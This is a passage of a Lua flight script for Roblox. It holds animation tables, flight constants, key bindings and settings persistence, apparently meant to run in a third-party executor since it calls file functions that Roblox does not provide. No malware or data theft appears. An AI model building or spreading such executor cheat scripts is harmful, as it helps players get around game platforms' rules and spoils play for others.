				AnimationId = "rbxassetid://85659907860049",
				Start = 1.6,
				End = 3,
				PlaybackSpeed = 1,
			},
			HomelanderV2 = {
				AnimationId = "rbxassetid://126046533185038",
				Start = 0.1,
				End = 4,
				PlaybackSpeed = 1,
			},
			IntimidatingFly = {
				AnimationId = "rbxassetid://113644780745425",
				Start = 0,
				End = 3,
				PlaybackSpeed = 1,
			},
			OmniMan = { AnimationId = "rbxassetid://117018025684593", Start = 0, End = 2, PlaybackSpeed = 0.8 },
			SmugFly = { AnimationId = "rbxassetid://83065143783783", Start = 0, End = 4, PlaybackSpeed = 0.9 },
			MetroMan = { AnimationId = "rbxassetid://112816775283756", Start = 0, End = 3, PlaybackSpeed = 1 },
			LaidBackFlight = {
				AnimationId = "rbxassetid://130754299055067",
				Start = 0,
				End = 3,
				PlaybackSpeed = 1,
			},
			AuraFarming = {
				AnimationId = "rbxassetid://125294976115462",
				Start = 0,
				End = 4,
				PlaybackSpeed = 1,
			},
			DemonicFlight = {
				AnimationId = "rbxassetid://98789048056989",
				Start = 0,
				End = 4,
				PlaybackSpeed = 1,
			},
			CockyFlight = {
				AnimationId = "rbxassetid://121210361161914",
				Start = 0,
				End = 3,
				PlaybackSpeed = 1,
			},
			MainMarkII = { AnimationId = "rbxassetid://74775071938710", Start = 0, End = 4, PlaybackSpeed = 1 },
			AggressiveFlight = {
				AnimationId = "rbxassetid://95062290362918",
				Start = 0,
				End = 3,
				PlaybackSpeed = 1,
			},
			AltMark19 = { AnimationId = "rbxassetid://133330377145015", Start = 0, End = 4, PlaybackSpeed = 1 },
			LuffyGear5 = { AnimationId = "rbxassetid://87158263011660", Start = 0, End = 4, PlaybackSpeed = 1 },
			SpiderManPose = { AnimationId = "rbxassetid://117370624301002", Start = 0, End = 4, PlaybackSpeed = 1 },
			Aizen = { AnimationId = "rbxassetid://83896268225208", Start = 0, End = 4, PlaybackSpeed = 1 },
		}
		local D = {
			Sinister2 = true,
			ViltrimiteMark = true,
			MustacheMark = true,
			Thragg = true,
			ZombieMark = true,
			RelaxedFly = true,
			AnnoyedIdle = true,
			BulletProofMark = true,
			LongHairMark = true,
			Sinisterv3 = true,
			MasklessMark = true,
			FlaxanMark = true,
			IntimidatingFly = true,
			OmniMan = true,
			SmugFly = true,
			MetroMan = true,
			LaidBackFlight = true,
			AuraFarming = true,
			DemonicFlight = true,
			CockyFlight = true,
			MainMarkII = true,
			AggressiveFlight = true,
			AltMark19 = true,
			LuffyGear5 = true,
			SpiderManPose = true,
			Aizen = true,
		}
		runtime.LEGACY_FORMAT_IDLES = {
			Conquest = true,
			ChillLevitate = true,
			CasualFloat = true,
			MohawkMark = true,
			BaldMark = true,
			PrisonerMark = true,
			TargetMark = true,
			SheistyMark = true,
			LuffyGear5 = true,
			UpsideDown = true,
			PreparedIdle = true,
			BasicIdle = true,
			ViltrimiteIdle = true,
		}
		runtime.SLOW_REPLICATION_IDLES = { TrackSuitMark = true, NoGoggles = true }
		local B = {
			{ label = "CASUAL", names = { "RelaxedFly", "LaidBackFlight", "ChillLevitate", "CasualFloat" } },
			{ label = "CONFIANTE E ESTILOSO", names = { "CockyFlight", "SmugFly", "AuraFarming" } },
			{
				label = "INTENSO",
				names = { "IntimidatingFly", "AnnoyedIdle", "DemonicFlight", "AggressiveFlight", "Conquest" },
			},
			{
				label = "MARCAS E VARIAÇÕES",
				names = {
					"ViltrimiteMark",
					"TrackSuitMark",
					"BaldMark",
					"LongHairMark",
					"FlaxanMark",
					"MasklessMark",
					"BulletProofMark",
					"PrisonerMark",
					"TargetMark",
					"SheistyMark",
					"NoGoggles",
					"AltMark19",
					"MainMarkII",
					"MainInvincible",
					"MohawkMark",
					"MustacheMark",
					"Sinister2",
					"Sinisterv3",
					"ZombieMark",
				},
			},
			{
				label = "POSES EXCLUSIVAS",
				names = {
					"UpsideDown",
					"Thragg",
					"PreparedIdle",
					"BasicIdle",
					"ViltrimiteIdle",
					"MetroMan",
					"OmniMan",
					"SpiderManPose",
				},
			},
			{ label = "ANIME", names = { "Aizen", "LuffyGear5" } },
			{ label = "HOMELANDER", names = { "HomelanderV2" } },
		}
		local Z = {
			MustacheMark = "Marca de Bigode",
			Thragg = "Thragg",
			RelaxedFly = "Voo Relaxado",
			ZombieMark = "Marca Zumbi",
			ChillLevitate = "Levitação Relaxante",
			ViltrimiteMark = "Marca Viltrimite",
			NoGoggles = "Sem Óculos",
			TargetMark = "Marca Alvo",
			Sinisterv3 = "Sinistro v3",
			TrackSuitMark = "Marca de Moletom",
			BaldMark = "Marca Careca",
			LongHairMark = "Marca Cabelo Longo",
			FlaxanMark = "Marca Flaxan",
			MasklessMark = "Marca Sem Máscara",
			BulletProofMark = "Marca Blindada",
			PrisonerMark = "Marca Prisioneiro",
			UpsideDown = "De Cabeça para Baixo",
			CasualFloat = "Flutuação Casual",
			SheistyMark = "Marca Suspeita",
			PreparedIdle = "Pose Preparada",
			AnnoyedIdle = "Pose Irritada",
			ViltrimiteIdle = "Pose Viltrimite",
			Sinister2 = "Sinistro 2",
			Conquest = "Conquista",
			MohawkMark = "Marca Moicano",
			MainInvincible = "Principal Hpxfly",
			BasicIdle = "Pose Básica",
			HomelanderV2 = "Pose do Homelander",
			IntimidatingFly = "Voo Intimidante",
			OmniMan = "Homem Omni",
			SmugFly = "Voo Confiante",
			MetroMan = "Homem Metro",
			LaidBackFlight = "Voo Tranquilo",
			AuraFarming = "Coleta de Aura",
			DemonicFlight = "Voo Demoníaco",
			CockyFlight = "Voo Arrogante",
			MainMarkII = "Marca Principal II",
			AggressiveFlight = "Voo Agressivo",
			AltMark19 = "Marca Alternativa 19",
			LuffyGear5 = "Gear 5 Luffy",
			SpiderManPose = "Pose do Homem-Aranha",
		}
		local F = {
			Homelander = { AnimationId = "rbxassetid://123190971900678", LiftStart = 0.7, LiftEnd = 1.9 },
			Backflip = { AnimationId = "rbxassetid://117373674181293", LiftStart = 0.3, LiftEnd = 1.3 },
			StandardJump = { AnimationId = "rbxassetid://114876124622442", LiftStart = 0.5, LiftEnd = 1.4 },
			SuperheroTakeoff = { AnimationId = "rbxassetid://121819878437751", LiftStart = 0.7, LiftEnd = 1.4 },
			SuperheroTakeoff2 = { AnimationId = "rbxassetid://91788124131212", LiftStart = 0.4, LiftEnd = 1 },
			YujiJumps = {
				AnimationId = "rbxassetid://139982320267456",
				LiftStart = 1,
				LiftEnd = 1.6,
				BlendToIdle = true,
			},
			CleanTakeoff = { AnimationId = "rbxassetid://113636384951824", LiftStart = 0.7, LiftEnd = 1.4 },
		}
		local v = {
			"Homelander",
			"Backflip",
			"StandardJump",
			"SuperheroTakeoff",
			"SuperheroTakeoff2",
			"YujiJumps",
			"CleanTakeoff",
		}
		local q = {
			Homelander = "Homelander",
			Backflip = "Mortal",
			StandardJump = "Salto Padrão",
			SuperheroTakeoff = "Decolagem de Super-herói",
			SuperheroTakeoff2 = "Decolagem de Super-herói 2",
			YujiJumps = "Saltos do Yuji",
			CleanTakeoff = "Decolagem Limpa",
		}
		local h = {
			{ id = "HL1", name = "Acelerador Homelander 1", animId = "rbxassetid://115250948577308", speed = 1 },
			{ id = "HL2", name = "Acelerador Homelander 2", animId = "rbxassetid://92365791487740", speed = 1 },
			{ id = "HL3", name = "Acelerador Homelander 3", animId = "rbxassetid://133595981289603", speed = 1 },
			{ id = "HL4", name = "Acelerador Homelander 4", animId = "rbxassetid://101291673584393", speed = 1 },
			{ id = "OM1", name = "Acelerador Marca Omni 1", animId = "rbxassetid://101291673584393", speed = 1 },
			{ id = "OM2", name = "Acelerador Marca Omni 2", animId = "rbxassetid://99148979036185", speed = 1 },
			{ id = "OM3", name = "Acelerador Marca Omni 3", animId = "rbxassetid://122539086743264", speed = 1 },
			{ id = "OM4", name = "Acelerador Marca Omni 4", animId = "rbxassetid://135173907834391", speed = 1 },
			{ id = "SB1", name = "Acelerador Simples", animId = "rbxassetid://80551120256872", speed = 1 },
			{ id = "SB2", name = "Acelerador Simples II", animId = "rbxassetid://140087168717341", speed = 1 },
			{ id = "TY1", name = "Acelerador Estilizado", animId = "rbxassetid://137006704296145", speed = 1 },
			{ id = "CAT1", name = "Acelerador Gato 1", animId = "rbxassetid://115467469253904", speed = 1 },
			{ id = "CAT2", name = "Acelerador Gato 2", animId = "rbxassetid://139048574848085", speed = 1 },
			{ id = "SUB1", name = "Subaru - Subindo Escadas", animId = "rbxassetid://94802123174526", speed = 1 },
			{ id = "SM1", name = "Acelerador Marca Listrada", animId = "rbxassetid://106345021112927", speed = 1 },
			{ id = "AG1", name = "Acelerador Agressivo", animId = "rbxassetid://120303626369803", speed = 1 },
			{
				id = "IS1",
				name = "Voo Show do Hpxfly",
				animId = "rbxassetid://119001805544665",
				speed = 1,
			},
		}
		local W = {}
		for U, C in ipairs(h) do
			W[C.id] = C
		end
		local c = {
			Homelander = { "HL1", "HL2", "HL3", "HL4" },
			["Omni-Mark"] = { "OM1", "OM2", "OM3", "OM4" },
			Spotlight = { "SB1", "TY1", "AG1", "IS1" },
			Gato = { "CAT1", "CAT2" },
			Subaru = { "SUB1", "SUB1", "SUB1", "SUB1" },
		}
		local f = { "Homelander", "Omni-Mark", "Spotlight", "Gato", "Subaru" }
		local d = "Omni-Mark"
		local y = { "OM1", "OM2", "OM3", "OM4" }
		local w = {
			{ AnimationId = "rbxassetid://101291673584393", PlaybackSpeed = 1 },
			{ AnimationId = "rbxassetid://99148979036185", PlaybackSpeed = 1 },
			{ AnimationId = "rbxassetid://122539086743264", PlaybackSpeed = 1 },
			{ AnimationId = "rbxassetid://135173907834391", PlaybackSpeed = 1 },
		}
		function FlyController.applyBoostAnimSelections()
			for U = 1, 4, 1 do
				local C = W[y[U]]
				if C then
					w[U].AnimationId = C.animId
					w[U].PlaybackSpeed = C.speed
				end
			end
		end
		local flightConfig = {
			TILT_GYRO_ANGLE = 12,
			BACK_TILT_ANGLE = 20,
			BASE_SPEED = 50,
			BOOST_SPEEDS = { 100, 250, 400, 600 },
			CRASH_SPEED_THRESHOLD = 55,
			CRASH_CONTACT_THRESHOLD = 2.5,
			BOOST_CHARGE_TIMES = { 0.5, 0.45, 0.1, 0 },
			BOOST_CHARGE_FACTORS = { 0.12, 0.12, 0.65, 1 },
			FOV_BASE = 70,
			FOV_WALKING = 75,
			FOV_CRUISE = 82,
			FOV_BOOST1 = 92,
			FOV_BOOST2 = 105,
			FOV_BOOST3 = 118,
			FOV_BOOST4 = 135,
			FOV_LERP_SPEED = 6,
			CRASH_DIVE_ANGLE_DEFAULT = 55,
			SKIM_HEIGHT = 2,
			SKIM_MIN_GAP = 0.8,
			BOOST_SWAY_ROLL = math.rad(12),
			BOOST_SWAY_SPEED = 2.2,
			BOOST_BANK_ROLL = math.rad(30),
			BOOST_TURN_YAW = math.rad(10),
			LEAN_SMOOTHING = 6,
			CAM_TURN_FULL_RATE = math.rad(160),
			SPIRAL_DURATION = 1.1,
			SPIRAL_MIN_GAP = 6,
			SPIRAL_MAX_GAP = 14,
			LEAN_ROLL_START = 0.5,
			LEAN_ROLL_CHANCE = 0.7,
			ROLL_COOLDOWN = 1.5,
			FLUCT_AMOUNT = 0.07,
			BODY_SHAKE_MAX = 5,
			LAND_SHAKE_PER_STUD = 0.0125,
			LAND_SHAKE_MIN = 0.08,
			LAND_SHAKE_MAX = 0.75,
			LAND_SCAN_RANGE = 100,
			LAND_FOOT_THRESHOLD = 0.5,
			LAND_FAST_THRESHOLD = 20,
			LAND_SLOW_THRESHOLD = 5,
			LAND_MAX_SPEED = 220,
			LAND_SLOW_SPEED = 10,
			LAND_HEIGHT_SCALE = 0.55,
			HEAD_PART_NAME = "Head",
			FP_SENSITIVITY = 0.004,
			KEY_TOGGLE = Enum.KeyCode.F,
			KEY_FORWARD = Enum.KeyCode.W,
			KEY_BACK = Enum.KeyCode.S,
			KEY_LEFT = Enum.KeyCode.A,
			KEY_RIGHT = Enum.KeyCode.D,
			KEY_UP = Enum.KeyCode.Space,
			KEY_DOWN = Enum.KeyCode.LeftControl,
			KEY_BOOST = Enum.KeyCode.Q,
			KEY_MENU = Enum.KeyCode.M,
			KEY_QUICK_CRASH = Enum.KeyCode.C,
			KEY_QUICK_WALL = Enum.KeyCode.Y,
			KEY_QUICK_FP = Enum.KeyCode.V,
			SCRIPT_VERSION = "v2.0",
			VERSION_CHECK_URL = "https://raw.githubusercontent.com/396abc/Script/refs/heads/main/InvincibleFlyVersionPC.lua",
			CRASH_ANIM_ID = "rbxassetid://110827092007294",
			CRASH_SOUND_ID = "rbxassetid://136318713426170",
			NOTIFICATION_SOUND_ID = "rbxassetid://131390520971848",
			WALL_SFX_FLASHBANG = "rbxassetid://18939003571",
			WALL_SFX_IMPACT_EXTRA = "rbxassetid://128515243701252",
			WALL_FLASH_MIN_ALPHA = 0.5,
			WALL_FLASH_MAX_ALPHA = 0.97,
			WALL_FLASH_MIN_DURATION = 5,
			WALL_FLASH_MAX_DURATION = 20,
		}
		local flightState = {
			flying = false,
			transitioning = false,
			boostLevel = 0,
			wasMoving = false,
			isCharging = false,
			speedScale = 1,
			currentFOV = flightConfig.FOV_BASE,
			isFirstPerson = false,
			fpWanted = false,
			fpYaw = 0,
			fpPitch = 0,
			takingOff = false,
			crashEnabled = true,
			takeoffsEnabled = true,
			smoothLandingsEnabled = true,
			hoverEnabled = true,
			sfxEnabled = true,
			sfxVolume = 1,
			vfxEnabled = true,
			wallImpactEnabled = true,
			boostShakeIntensity = 1,
			boostChargeDelayEnabled = true,
			idlePendingRefly = false,
			quickTogglesEnabled = false,
			driftAmount = 0,
			lastBoostedTime = 0,
			fpShakePitch = 0,
			fpShakeYaw = 0,
			fpShakeRoll = 0,
			fpShakeOffsetX = 0,
			fpShakeOffsetY = 0,
			fpShakeTrauma = 0,
			isDead = false,
		}
		function FlyController.isSubaruBoostActive()
			local level = flightState.boostLevel
			return flightState.flying and level >= 1 and level <= 4 and y[level] == "SUB1"
		end
		local movementKeys = { F = 0, B = 0, L = 0, R = 0, U = 0, D = 0 }
		function FlyController.readTouchStick()
			-- O PlayerModule mais novo publica o movimento pelo Input Action System.
			local moveAction = runtime.touchMoveAction
			if not (moveAction and moveAction.Parent) and os.clock() >= (runtime.nextTouchActionLookup or 0) then
				runtime.nextTouchActionLookup = os.clock() + 1
				local starterModule = game:GetService("StarterPlayer"):FindFirstChild("PlayerModule")
				local contexts = localPlayer:FindFirstChild("InputContexts")
					or (starterModule and starterModule:FindFirstChild("InputContexts"))
				local characterContext = contexts and contexts:FindFirstChild("CharacterContext")
				local candidate = characterContext and characterContext:FindFirstChild("MoveAction")
				moveAction = candidate and candidate:IsA("InputAction") and candidate or nil
				runtime.touchMoveAction = moveAction
			end
			if moveAction and moveAction.Parent and moveAction.Enabled then
				local axis = moveAction:GetState()
				if typeof(axis) == "Vector2" then
					return Vector3.new(axis.X, 0, -axis.Y)
				end
			end

			-- No PlayerModule classico, o vetor do thumbstick ja e relativo a camera.
			if not runtime.lookedUpTouchControls then
				runtime.lookedUpTouchControls = true
				task.defer(function()
					local playerScripts = localPlayer:FindFirstChildOfClass("PlayerScripts")
					local playerModule = playerScripts and playerScripts:FindFirstChild("PlayerModule")
					if not playerModule or not playerModule:IsA("ModuleScript") then return end
					local ok, controls = pcall(function()
						return require(playerModule):GetControls()
					end)
					if ok and type(controls) == "table" and type(controls.GetMoveVector) == "function" then
						runtime.touchControls = controls
					end
				end)
			end
			if runtime.touchControls then
				local axis = runtime.touchControls:GetMoveVector()
				if typeof(axis) == "Vector3" then
					return Vector3.new(axis.X, 0, axis.Z)
				end
			end
			return nil
		end
		function FlyController.getMovementInput(cameraFrame)
			local keys = Vector3.new(
				movementKeys.L + movementKeys.R,
				movementKeys.U + movementKeys.D,
				movementKeys.F + movementKeys.B
			)
			if keys.Magnitude > 0 or not isTouchInput(UserInputService) then
				return keys, 1
			end
			local stick = FlyController.readTouchStick()
			if not stick and humanoid and cameraFrame then
				local direction = humanoid.MoveDirection
				local right = cameraFrame.RightVector
				local flatRight = Vector3.new(right.X, 0, right.Z)
				if flatRight.Magnitude > 0.001 then
					flatRight = flatRight.Unit
					local flatForward = Vector3.new(flatRight.Z, 0, -flatRight.X)
					stick = Vector3.new(direction:Dot(flatRight), 0, -direction:Dot(flatForward))
				end
			end
			stick = stick or Vector3.zero
			return stick, math.min(stick.Magnitude, 1)
		end
		function FlyController.updateBoostLevel(level)
			flightState.boostLevel = level
			if startup.onBoostLevelChanged then
				startup.onBoostLevelChanged(level)
			end
		end
		local r = 1
		local k = 1
		local m = 1
		local M = 1
		local T = 1
		local a = 0.8
		local z = 2.9
		local S = a
		local K = z
		local b, I
		local x = {}
		local g = { active = nil, replicated = nil, lastTiltDir = 0 }
		local R = "RelaxedFly"
		local s = "Homelander"
		local j = nil
		local firstPersonState = { conn = nil, mouseConn = nil, hidden = {} }
		local G = (isfile and (isfolder and (writefile and (readfile and makefolder)))) and true or false
		do
			local function U(U, C)
				if type(U) ~= "function" then
					return U
				end
				return function(J, ...)
					if type(J) ~= "string" then
						return C
					end
					local E, N = pcall(U, J, ...)
					if E then
						return N
					end
					return C
				end
			end
			isfolder = U(isfolder, false)
			isfile = U(isfile, false)
			makefolder = U(makefolder, nil)
			writefile = U(writefile, nil)
			readfile = U(readfile, nil)
		end
		runtime.SETTINGS_DIR = "InvincibleFly_FE"
		runtime.SETTINGS_FILE = "InvincibleFly_FE/settings.json"
		function runtime.ensureSettingsFolder()
			local U = runtime.SETTINGS_DIR
			if type(U) ~= "string" or U == "" then
				U = "InvincibleFly_FE"
			end
			if type(isfolder) ~= "function" or type(makefolder) ~= "function" then
				return false
			end
			local C, J = pcall(isfolder, U)
			if C and J == true then
				return true
			end
			pcall(makefolder, U)
			local E, N = pcall(isfolder, U)
			return E and N == true
		end
		runtime.ANNOUNCE_FILE = "InvincibleFly_FE/v15_announcement_read.json"
		local n = {
			{ id = "fly", label = "Alternar Voo", labelKey = "bind_fly", cfg = "KEY_TOGGLE", default = "F" },
			{ id = "boost", label = "Alternar Acelerador", labelKey = "bind_boost", cfg = "KEY_BOOST", default = "Q" },
			{ id = "up", label = "Subir", labelKey = "bind_up", cfg = "KEY_UP", default = "Space" },
			{
				id = "down",
				label = "Descer",
				labelKey = "bind_down",
				cfg = "KEY_DOWN",
				default = "LeftControl",
			},
			{
				id = "quickCrash",
				label = "Alternar Quedas",
				labelKey = "label_quick_toggle_crash",
				cfg = "KEY_QUICK_CRASH",
				default = "C",
				quickToggle = true,
			},
			{
				id = "quickWall",
				label = "Alternar Impactos",
				labelKey = "label_quick_toggle_wall",
				cfg = "KEY_QUICK_WALL",
				default = "Y",
				quickToggle = true,
			},
			{
				id = "quickFp",
				label = "Alternar Primeira Pessoa",
				labelKey = "label_quick_toggle_fp",
				cfg = "KEY_QUICK_FP",
				default = "V",
				quickToggle = true,
			},
		}
		local i = { "KEY_FORWARD", "KEY_BACK", "KEY_LEFT", "KEY_RIGHT" }
		function FlyController.isShiftKeyName(name)
			return name == "LeftShift" or name == "RightShift"
		end
		function FlyController.defaultSettings()
			local U = {
				binds = {},
				enableFlyKey = "Unbound",
				crashEnabled = true,
				takeoffsEnabled = true,
				smoothLandingsEnabled = true,
				hoverEnabled = true,
				sfxEnabled = true,
				vfxEnabled = true,
				wallImpactEnabled = false,
				fpWanted = false,
				boostShakeIntensity = 1,
				boostChargeDelayEnabled = true,
				quickTogglesEnabled = false,
				driftAmount = 0,
				crashDiveAngle = 55,
				speedFluctuation = true,
				camBankEnabled = true,
				leanRollsEnabled = false,
				spiralsEnabled = false,
				bodyShake = 1,
				wallDefaultOffApplied = true,
				diveDefault55Applied = true,
				currentIdle = "RelaxedFly",
				currentTakeoff = "Homelander",
				boostPreset = "Omni-Mark",
				boostLevelIds = { "OM1", "OM2", "OM3", "OM4" },
				subaruImpulse1Applied = false,
				speedMultipliers = { Base = 1, Boost1 = 1, Boost2 = 1, Boost3 = 1, Boost4 = 1 },
				hover = { Height = a, Speed = z },
			}
			for C, J in ipairs(n) do
				U.binds[J.id] = J.default
			end
			return U
		end
		function FlyController.saveSettings(U)
			if not G then
				return
			end
			pcall(function()
				writefile(runtime.SETTINGS_FILE, HttpService:JSONEncode(U))
			end)
		end
		function FlyController.loadSettingsFile()
			local C = FlyController.defaultSettings()
			if not G then
				return C
			end
			pcall(function()
				runtime.ensureSettingsFolder()
				if not isfile(runtime.SETTINGS_FILE) then
					writefile(runtime.SETTINGS_FILE, HttpService:JSONEncode(C))
				end
			end)
			pcall(function()
				local U = HttpService:JSONDecode(readfile(runtime.SETTINGS_FILE))
				if type(U) ~= "table" then
					return
				end
				if type(U.binds) == "table" then
					for J, E in ipairs(n) do
						local N = U.binds[E.id]
						if type(N) == "string" then
							if N == "Unbound" or N == "None" then
								C.binds[E.id] = "Unbound"
							else
								local U, J = pcall(function()
									return Enum.KeyCode[N]
								end)
								if U and J then
									C.binds[E.id] = N
								end
							end
						end
					end
				end
				if type(U.enableFlyKey) == "string" then
					if U.enableFlyKey == "Unbound" or U.enableFlyKey == "None" then
						C.enableFlyKey = "Unbound"
					else
						local validKey, keyCode = pcall(function()
							return Enum.KeyCode[U.enableFlyKey]
						end)
						if validKey and keyCode then
							C.enableFlyKey = U.enableFlyKey
						end
					end
				end
				if type(U.crashEnabled) == "boolean" then
					C.crashEnabled = U.crashEnabled
				end
				if type(U.takeoffsEnabled) == "boolean" then
					C.takeoffsEnabled = U.takeoffsEnabled
				end
				if type(U.smoothLandingsEnabled) == "boolean" then
					C.smoothLandingsEnabled = U.smoothLandingsEnabled
				end
				if type(U.hoverEnabled) == "boolean" then
					C.hoverEnabled = U.hoverEnabled
				end
				if type(U.sfxEnabled) == "boolean" then
					C.sfxEnabled = U.sfxEnabled
				end
				if type(U.sfxVolume) == "number" then
					C.sfxVolume = math.clamp(U.sfxVolume, 0, 1)
				end
				if type(U.vfxEnabled) == "boolean" then
					C.vfxEnabled = U.vfxEnabled
				end
				if type(U.wallImpactEnabled) == "boolean" then
					C.wallImpactEnabled = U.wallImpactEnabled
				end
				if type(U.fpWanted) == "boolean" then
					C.fpWanted = U.fpWanted
				end
				if type(U.boostShakeIntensity) == "number" then
					C.boostShakeIntensity = math.clamp(U.boostShakeIntensity, 0, 3)
				end
				if type(U.boostChargeDelayEnabled) == "boolean" then
					C.boostChargeDelayEnabled = U.boostChargeDelayEnabled
				end
				if type(U.quickTogglesEnabled) == "boolean" then
					C.quickTogglesEnabled = U.quickTogglesEnabled
				end
				if type(U.driftAmount) == "number" then
					C.driftAmount = math.clamp(U.driftAmount, 0, 1)
				end
				if type(U.crashDiveAngle) == "number" then
					C.crashDiveAngle = math.clamp(U.crashDiveAngle, 10, 80)
				end
				if U.diveDefault55Applied ~= true and C.crashDiveAngle == 40 then
					C.crashDiveAngle = 55
				end
				if type(U.bodyShake) == "number" then
					C.bodyShake = math.clamp(U.bodyShake, 0, 2)
				end
				for J, E in ipairs({
					"speedFluctuation",
					"camBankEnabled",
					"leanRollsEnabled",
					"spiralsEnabled",
					}) do
					if type(U[E]) == "boolean" then
						C[E] = U[E]
					end
				end
				if U.wallDefaultOffApplied ~= true then
					C.wallImpactEnabled = false
				end
				if type(U.currentIdle) == "string" and idleAnimations[U.currentIdle] then
					C.currentIdle = U.currentIdle
				end
				if type(U.currentTakeoff) == "string" and F[U.currentTakeoff] then
					C.currentTakeoff = U.currentTakeoff
				end
				if type(U.boostPreset) == "string" and (c[U.boostPreset] or U.boostPreset == "Custom") then
					C.boostPreset = U.boostPreset
				end
				if type(U.boostLevelIds) == "table" then
					local J = {}
					for E = 1, 4, 1 do
						local N = U.boostLevelIds[E]
						J[E] = (type(N) == "string" and W[N]) and N or C.boostLevelIds[E]
					end
					C.boostLevelIds = J
				end
				if U.subaruImpulse1Applied == true and U.boostPreset == "Subaru" then
					C.boostPreset = "Omni-Mark"
					C.boostLevelIds = { "OM1", "OM2", "OM3", "OM4" }
				end

				if type(U.speedMultipliers) == "table" then
					for U, J in pairs(U.speedMultipliers) do
						if type(J) == "number" then
							C.speedMultipliers[U] = J
						end
					end
				end
				if type(U.hover) == "table" then
					if type(U.hover.Height) == "number" then
						C.hover.Height = U.hover.Height
					end
					if type(U.hover.Speed) == "number" then
						C.hover.Speed = U.hover.Speed
					end
				end
			end)
			-- Migrate old Shift shortcuts without overwriting other custom bindings.
			local usedKeys = { [flightConfig.KEY_MENU.Name] = true }
			for _, configName in ipairs(i) do
				usedKeys[flightConfig[configName].Name] = true
			end
			for _, bind in ipairs(n) do
				local name = C.binds[bind.id]
				if name and not FlyController.isShiftKeyName(name) then
					usedKeys[name] = true
				end
			end
			local bindsChanged = false
			if FlyController.isShiftKeyName(C.enableFlyKey) then
				C.enableFlyKey = "Unbound"
				bindsChanged = true
			elseif C.enableFlyKey then
				usedKeys[C.enableFlyKey] = true
			end
			for _, bind in ipairs(n) do
				if FlyController.isShiftKeyName(C.binds[bind.id]) then
					local replacement = usedKeys[bind.default] and "Unbound" or bind.default
					C.binds[bind.id] = replacement
					usedKeys[replacement] = true
					bindsChanged = true
				end
			end
			if bindsChanged then
				FlyController.saveSettings(C)
			end
			return C
		end
		local savedSettings = FlyController.loadSettingsFile()
		-- The panel owns its enable shortcut; a saved flight key must never enable it.
		function FlyController.applyBinds()
			for U, C in ipairs(n) do
				local J = savedSettings.binds[C.id]
				if J and (J ~= "Unbound" and J ~= "None") then
					local U, E = pcall(function()
						return Enum.KeyCode[J]
					end)
					if U and E then
						flightConfig[C.cfg] = E
					end
				else
					flightConfig[C.cfg] = nil
				end
			end
		end
		FlyController.applyBinds()
		flightState.crashEnabled = savedSettings.crashEnabled
		flightState.takeoffsEnabled = savedSettings.takeoffsEnabled
		flightState.smoothLandingsEnabled = savedSettings.smoothLandingsEnabled
		flightState.hoverEnabled = savedSettings.hoverEnabled
		flightState.sfxEnabled = savedSettings.sfxEnabled
		flightState.sfxVolume = savedSettings.sfxVolume or 1
		flightState.vfxEnabled = savedSettings.vfxEnabled
		flightState.wallImpactEnabled = savedSettings.wallImpactEnabled
		flightState.fpWanted = savedSettings.fpWanted or false
		flightState.boostShakeIntensity = savedSettings.boostShakeIntensity or 1
		flightState.boostChargeDelayEnabled = (savedSettings.boostChargeDelayEnabled ~= false)
		flightState.quickTogglesEnabled = (savedSettings.quickTogglesEnabled == true)
		flightState.driftAmount = savedSettings.driftAmount or 0
		flightState.crashDiveAngle = savedSettings.crashDiveAngle or flightConfig.CRASH_DIVE_ANGLE_DEFAULT
		flightState.speedFluctuation = savedSettings.speedFluctuation ~= false
		flightState.camBankEnabled = savedSettings.camBankEnabled ~= false
		flightState.leanRollsEnabled = savedSettings.leanRollsEnabled == true
		flightState.spiralsEnabled = savedSettings.spiralsEnabled == true
		flightState.bodyShake = savedSettings.bodyShake or 1
		R = savedSettings.currentIdle
		s = savedSettings.currentTakeoff
		d = savedSettings.boostPreset
		y = { table.unpack(savedSettings.boostLevelIds) }
		FlyController.applyBoostAnimSelections()
		r = savedSettings.speedMultipliers.Base or 1
		k = savedSettings.speedMultipliers.Boost1 or 1
		m = savedSettings.speedMultipliers.Boost2 or 1
		M = savedSettings.speedMultipliers.Boost3 or 1
		T = savedSettings.speedMultipliers.Boost4 or 1
		S = savedSettings.hover.Height or a
		K = savedSettings.hover.Speed or z
		function FlyController.persistSettings()
			savedSettings.enableFlyKey = startup.key and startup.key.Name or "Unbound"
			savedSettings.crashEnabled = flightState.crashEnabled
			savedSettings.takeoffsEnabled = flightState.takeoffsEnabled
			savedSettings.smoothLandingsEnabled = flightState.smoothLandingsEnabled
			savedSettings.hoverEnabled = flightState.hoverEnabled
			savedSettings.sfxEnabled = flightState.sfxEnabled
			savedSettings.sfxVolume = flightState.sfxVolume
			savedSettings.vfxEnabled = flightState.vfxEnabled
			savedSettings.wallImpactEnabled = flightState.wallImpactEnabled
			savedSettings.fpWanted = flightState.fpWanted
			savedSettings.boostShakeIntensity = flightState.boostShakeIntensity
			savedSettings.boostChargeDelayEnabled = flightState.boostChargeDelayEnabled
			savedSettings.quickTogglesEnabled = flightState.quickTogglesEnabled
			savedSettings.driftAmount = flightState.driftAmount
			savedSettings.crashDiveAngle = flightState.crashDiveAngle
			savedSettings.speedFluctuation = flightState.speedFluctuation
			savedSettings.camBankEnabled = flightState.camBankEnabled
			savedSettings.leanRollsEnabled = flightState.leanRollsEnabled
			savedSettings.spiralsEnabled = flightState.spiralsEnabled
			savedSettings.bodyShake = flightState.bodyShake
			savedSettings.wallDefaultOffApplied = true
			savedSettings.diveDefault55Applied = true
			savedSettings.currentIdle = R
			savedSettings.currentTakeoff = s
			savedSettings.boostPreset = d
			savedSettings.boostLevelIds = { table.unpack(y) }
			savedSettings.subaruImpulse1Applied = true
			savedSettings.speedMultipliers = { Base = r, Boost1 = k, Boost2 = m, Boost3 = M, Boost4 = T }
			savedSettings.hover = { Height = S, Speed = K }
			FlyController.saveSettings(savedSettings)
		end
		function FlyController.prettyKeyName(U)
			if not U then
				return "Sem tecla"
			end
			return (U.Name:gsub("(%l)(%u)", "%1 %2"))
		end
		function FlyController.loadAnim(U)
			local C = Instance.new("Animation")
			C.AnimationId = U
			return animator:LoadAnimation(C)
		end
		local Cg = 0.35
		function FlyController.fadeOutAndDestroy(U, C)
			if not U then
				return
			end
			C = C or Cg
			runtime.fadingTracks[U] = true
			pcall(function()
				if U.IsPlaying then
					U:Stop(C)
				end
			end)
			task.delay(C + 0.05, function()
				pcall(function()
					U:Destroy()
				end)
				runtime.fadingTracks[U] = nil
			end)
		end
		function FlyController.cacheAnimationId(C)
			if not C then
				return
			end
			task.spawn(function()
				local E, N = pcall(function()
					return FlyController.loadAnim(C)
				end)
				if not (E and N) then
					return
				end
